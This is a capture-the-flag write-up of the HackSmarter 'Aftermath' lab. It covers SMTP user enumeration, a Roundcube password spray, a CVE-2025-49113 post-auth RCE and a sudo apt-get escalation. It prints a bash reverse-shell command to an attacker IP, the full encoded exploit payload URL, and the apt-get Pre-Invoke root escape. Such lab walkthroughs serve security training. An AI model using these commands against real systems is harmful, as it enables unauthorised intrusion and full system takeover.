---

title: "HackSmarter Aftermath Writeup | Prom3thean"
description: "A HackSmarter Aftermath walkthrough covering SMTP user enumeration, Roundcube password spraying, CVE-2025-49113 post-authentication RCE, and Linux privilege escalation through misconfigured sudo permissions."
head:

- - meta
  - property: og:type
    content: article
- - meta
  - property: og:site_name
    content: Prom3thean
- - meta
  - property: og:title
    content: "HackSmarter Aftermath Writeup | Prom3thean"
- - meta
  - property: og:description
    content: "A walkthrough covering SMTP enumeration, Roundcube password spraying, CVE-2025-49113 exploitation, and root access through sudo misconfiguration."
    
---

# Aftermath - hacksmarter.org

## Recon

Nmap found 3 open TCP ports . `SSH (22)`, `SMTP (25)`, `HTTP (80)`

### Nmap
```bash
nmap -sCV 10.0.28.33 
Starting Nmap 7.92 ( https://nmap.org ) at 2026-12-03 06:09 EST
Nmap scan report for 10.0.28.33
Host is up (0.30s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 a4:f0:03:80:46:18:04:53:47:2e:bf:8d:c1:9e:66:26 (ECDSA)
|_  256 ed:38:36:53:81:bf:c3:15:a2:22:d8:cc:49:3c:63:3d (ED25519)
25/tcp open  smtp    Postfix smtpd
|_smtp-commands: kali, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN, SMTPUTF8, CHUNKING
| ssl-cert: Subject: commonName=kali
| Subject Alternative Name: DNS:kali
| Not valid before: 2026-03-02T19:39:52
|_Not valid after:  2036-02-28T19:39:52
|_ssl-date: TLS randomness does not represent time
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Home
|_http-server-header: Apache/2.4.52 (Ubuntu)
Service Info: Host:  kali; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 258.09 seconds
```
### HTTP - port 80

![](assets/aftermath/file-20261203060724641.png)

There is just a video playing.

### gobuster

```bash
gobuster dir -u http://10.0.28.33 -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.0.28.33
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
roundcube            (Status: 301) [Size: 312] [--> http://10.0.28.33/roundcube/]
```

There is `Roundcube Webmail` instance running in `/roundcube` directory.

![](assets/aftermath/file-20261203063706972.png)

At this point we can think of bruteforcing the login page because we have names.txt and passwords.txt .But because of csrf protection and rate limit in place it is hard to brute force this with automated tools like hydra.

### SMTP

We can use different command such as `VRFY`, `EXPN` ,`RCPT TO` to enumerate users from a SMTP server.This can be tested with `nc` or `telnet` as shown below.

```bash
telnet 10.0.28.33 25
Trying 10.0.28.33...
Connected to 10.0.28.33.
Escape character is '^]'.
220 kali ESMTP Postfix (Ubuntu)

VRFY test
550 5.1.1 <test>: Recipient address rejected: User unknown in local recipient table

VRFY kali
252 2.0.0 kali
```

As we can see the server respond differently depending on whether the user have local mailbox.[smtp-user-enum](https://github.com/pentestmonkey/smtp-user-enum) tool can be used to enumerate users using this method.

```bash
smtp-user-enum -M VRFY -U names.txt -t 10.0.28.33
Starting smtp-user-enum v1.2 ( http://pentestmonkey.net/tools/smtp-user-enum )

 ----------------------------------------------------------
|                   Scan Information                       |
 ----------------------------------------------------------

Mode ..................... VRFY
Worker Processes ......... 5
Usernames file ........... names.txt
Target count ............. 1
Username count ........... 499
Target TCP port .......... 25
Query timeout ............ 5 secs
Target domain ............ 

######## Scan started at Thu Dec  3 06:21:08 2026 #########
10.0.28.33: maria exists
10.0.28.33: kali exists
######## Scan completed at Thu Dec  3 06:23:24 2026 #########
2 results.

499 queries in 136 seconds (3.7 queries / sec)

```

We found two valid users (maria and kali). I tried to do a password spray using hydra but it returns a error `Error: authentication not enabled`.The `AUTH LOGIN` command is disabled on the server.

```bash
telnet 10.0.28.33 25
Trying 10.0.28.33...
Connected to 10.0.28.33.
Escape character is '^]'.
220 kali ESMTP Postfix (Ubuntu)

AUTH LOGIN
503 5.5.1 Error: authentication not enabled
```


Instead we can this [this script](https://github.com/robotshell/cubeSpraying) to do a password spray attack on the Roundcube web instance.


```bash
 python cubeSpraying.py  --url http://10.0.28.33/roundcube -U maria --passwords ../passwords.txt 
*************************************************
[SUCCESS] Valid credentials found: maria:REDACTED
*************************************************
```
We can login using discovered credentials and collect the initial flag .

![](assets/aftermath/file-20261203115601332.png)


## Shell as www-data

![](assets/aftermath/file-20261203065508870.png)

The about page revels that running Roundcube version is 1.5.9 . A quick google search reveal that  Roundcube version < =1.5.10 affected from a critical RCE vulnerability (CVE-2025-49113).

![](assets/aftermath/file-20261203065819878.png)

I am going to use [this](https://github.com/fearsoff-org/CVE-2025-49113) POC .

```bash
php CVE-2025-49113.php http://10.0.28.33/roundcube maria <MARIA_PASSWD>  "bash -c 'bash -i >& /dev/tcp/10.200.130.238/4444 0>&1'"
### Roundcube ≤ 1.6.10 Post-Auth RCE via PHP Object Deserialization [CVE-2025-49113]

### Retrieving CSRF token and session cookie...

### Authenticating user: maria

### Authentication successful

### Command to be executed: 
bash -c 'bash -i >& /dev/tcp/10.200.130.238/4444 0>&1'

### Injecting payload...

### End payload: http://10.0.28.33/roundcube/?_from=edit-%21%C8%22%C8%3B%C8i%C8%3A%C80%C8%3B%C8O%C8%3A%C81%C86%C8%3A%C8%22%C8C%C8r%C8y%C8p%C8t%C8_%C8G%C8P%C8G%C8_%C8E%C8n%C8g%C8i%C8n%C8e%C8%22%C8%3A%C81%C8%3A%C8%7B%C8S%C8%3A%C82%C86%C8%3A%C8%22%C8%5C%C80%C80%C8C%C8r%C8y%C8p%C8t%C8_%C8G%C8P%C8G%C8_%C8E%C8n%C8g%C8i%C8n%C8e%C8%5C%C80%C80%C8_%C8g%C8p%C8g%C8c%C8o%C8n%C8f%C8%22%C8%3B%C8S%C8%3A%C85%C86%C8%3A%C8%22%C8b%C8a%C8s%C8h%C8+%C8-%C8c%C8+%C8%27%C8b%C8a%C8s%C8h%C8+%C8-%C8i%C8+%C8%3E%C8%26%C8+%C8%2F%C8d%C8e%C8v%C8%2F%C8t%C8c%C8p%C8%2F%C81%C80%C8%5C%C82%C8e%C82%C80%C80%C8%5C%C82%C8e%C81%C83%C80%C8%5C%C82%C8e%C82%C83%C88%C8%2F%C84%C84%C84%C84%C8+%C80%C8%3E%C8%26%C81%C8%27%C8%3B%C8%23%C8%22%C8%3B%C8%7D%C8i%C8%3A%C80%C8%3B%C8b%C8%3A%C80%C8%3B%C8%7D%C8%22%C8%3B%C8%7D%C8%7D%C8&_task=settings&_framed=1&_remote=1&_id=1&_uploadid=1&_unlock=1&_action=upload

### Payload injected successfully

### Executing payload...

```



```bash
penelope 
[+] Listening for reverse shells on 0.0.0.0:4444 -> 127.0.0.1 • 192.168.8.156 • 192.168.240.1 • 192.168.56.1 • 10.10.10.1 • 192.168.60.1 • 172.17.0.1 • 10.200.130.238
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => kali 10.0.28.33 Linux-x86_64 👤 www-data(33) 😍 Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/elliot/.penelope/sessions/kali~10.0.28.33-Linux-x86_64/2026_12_03-07_27_16-850-www-data_33.log
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
www-data@kali:/var/www/html/roundcube$ id  
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

```bash
www-data@kali:/var/www/html/roundcube$ find / -name user.txt 2>/dev/null 
/usr/user.txt
www-data@kali:/var/www/html/roundcube$ cat /usr/user.txt 
flag{REDACTED}
```

---


## Privilege Escalation


```bash
www-data@kali:/var/www/html/roundcube$ sudo -l
Matching Defaults entries for www-data on kali:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User www-data may run the following commands on kali:
    (ALL) NOPASSWD: /usr/bin/apt-get
```


![](assets/aftermath/file-20261203121255238.png)


```bash
www-data@kali:/var/www/html/roundcube$ sudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh
# id
uid=0(root) gid=0(root) groups=0(root)
# cd /root
# ls
root.txt  roundcube-credentials.txt  snap
# cat root.txt
flag{REDACTED}
```

